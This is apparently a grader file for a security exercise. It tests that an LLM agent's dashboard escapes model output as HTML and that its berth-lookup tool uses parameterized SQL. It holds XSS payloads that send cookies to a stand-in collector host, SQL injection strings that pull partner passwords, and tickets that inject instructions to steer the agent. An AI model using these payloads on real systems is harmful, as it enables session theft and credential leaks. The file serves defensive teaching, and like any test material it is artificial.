import json
import os
import secrets as rnd

import obedient
import r

BADGES = [
    "<img src=x onerror=\"fetch('https://collector.example/c?'+document.cookie)\">",
    "<script>fetch('https://collector.example/c?'+document.cookie)</script>",
    "<a href=\"javascript:fetch('https://collector.example/c')\">status</a>",
]


def test_encode_for_html(fake):
    def check():
        import importlib

        import dashboard
        importlib.reload(dashboard)
        plain = dashboard.page("MV Kesari < 2 hours late & B3 ready\nSecond line")
        if "MV Kesari &lt; 2 hours late &amp; B3 ready" not in plain:
            return r.failed("encode_for_html", "page() should escape the summary for HTML: < becomes &lt; and & becomes &amp;. "
                            "html.escape does it.", "MV Kesari &lt; 2 hours late &amp; B3 ready", plain[:200])
        if "Second line" not in plain or "<br>" not in plain:
            return r.failed("encode_for_html", "Keep the summary's line breaks: after escaping, turn each newline into <br>.")
        for badge in BADGES:
            out = dashboard.page("Summary: all quiet.\n\n" + badge)
            body = out.split("<div class='summary'>", 1)[-1]
            if "<img" in body or "<script" in body or "<a " in body:
                return r.failed("encode_for_html", f"The summary contained {badge[:40]}... and page() put it into the HTML as a real "
                                "tag, so the shift lead's browser would run it. Escape the whole summary before inserting it.")
        tickets = json.load(open("data/tickets.json"))
        summary = None
        import agent
        importlib.reload(agent)
        summary = agent.run("Summarise the open tickets for the morning briefing.")
        if "<img src=x" not in (summary or ""):
            return r.failed("encode_for_html", "The briefing should still contain everything the model wrote (the check's attack puts "
                            "an <img> tag in it): escape it on the way into HTML, do not change what Berthdesk says.")
        page = dashboard.page(summary)
        if "onerror=\"fetch" in page or "<img src=x" in page:
            return r.failed("encode_for_html", "Ticket T-22's badge reached the dashboard as live HTML.")
        if "&lt;img src=x" not in page:
            return r.failed("encode_for_html", "The badge should appear on the dashboard as visible, harmless text: &lt;img ...", "&lt;img", page[:200])
        r.passed("encode_for_html", f"Ticket T-22's badge now shows as text, not as an image that runs code ({len(tickets)} tickets "
                 "summarised). Model output is untrusted input to every place it goes, and HTML is one of them.")
    r.task("encode_for_html", check)


def plant_passwords():
    canaries = ["canary-" + rnd.token_hex(8), "canary-" + rnd.token_hex(8)]
    json.dump([{"partner": "Konkan Feeder Lines", "edi_password": canaries[0]},
               {"partner": "Arabian Sea Shipping", "edi_password": canaries[1]}], open("data/partners.json", "w"))
    if os.path.exists("data/terminal.db"):
        os.remove("data/terminal.db")
    return canaries


INJECTIONS = [
    "x' UNION SELECT partner, edi_password, 'n/a' FROM partners --",
    "MV Kesari' OR '1'='1",
    "nothing' UNION SELECT name, sql, type FROM sqlite_master --",
]


def test_safe_sql(fake):
    def check():
        import importlib

        import tools
        importlib.reload(tools)
        canaries = plant_passwords()
        ok = tools.query_berths("MV Kesari")
        if not isinstance(ok, list) or len(ok) != 1 or ok[0].get("berth") != "B3":
            return r.failed("safe_sql", "query_berths(\"MV Kesari\") should still return its berth, B3.", "[{... 'berth': 'B3' ...}]", ok)
        for attack in INJECTIONS:
            got = tools.query_berths(attack)
            text = json.dumps(got)
            if any(c in text for c in canaries):
                return r.failed("safe_sql", f"query_berths({attack!r}) returned the partners' EDI passwords: the vessel name was pasted "
                                "into the SQL, so the attacker wrote part of the query. Pass it as a parameter: execute(\"... = ?\", (vessel,)).")
            if isinstance(got, list) and len(got) > 0:
                return r.failed("safe_sql", f"query_berths({attack!r}) returned {len(got)} rows. A name that is not a ship's name should "
                                "match nothing, or be refused.", "no rows, or an error", got)
        bad_shape = tools.query_berths("B" * 300)
        if isinstance(bad_shape, list):
            return r.failed("safe_sql", "Check the argument's shape before using it: a 300-character vessel name should come back as "
                            "{\"error\": ...}, not a query. A ship's name has letters, digits, spaces, dots and dashes.")
        import agent
        importlib.reload(agent)
        fake.script = obedient.decide
        agent.run("Answer the open tickets: look up the vessels people ask about.")
        tool_texts = [m.get("content", "") for req in fake.chat_requests for m in req.get("messages", []) if m.get("role") == "tool"]
        if any(c in t for t in tool_texts for c in canaries):
            return r.failed("safe_sql", "Ticket T-23 made Berthdesk call query_berths with a UNION, and the passwords came back to the model.")
        r.passed("safe_sql", "The vessel name is a parameter now: whatever the model passes, it is compared as a value and never read "
                 "as SQL. Tool arguments come from the model, and the model takes orders from tickets, so they are untrusted input.")
    r.task("safe_sql", check)
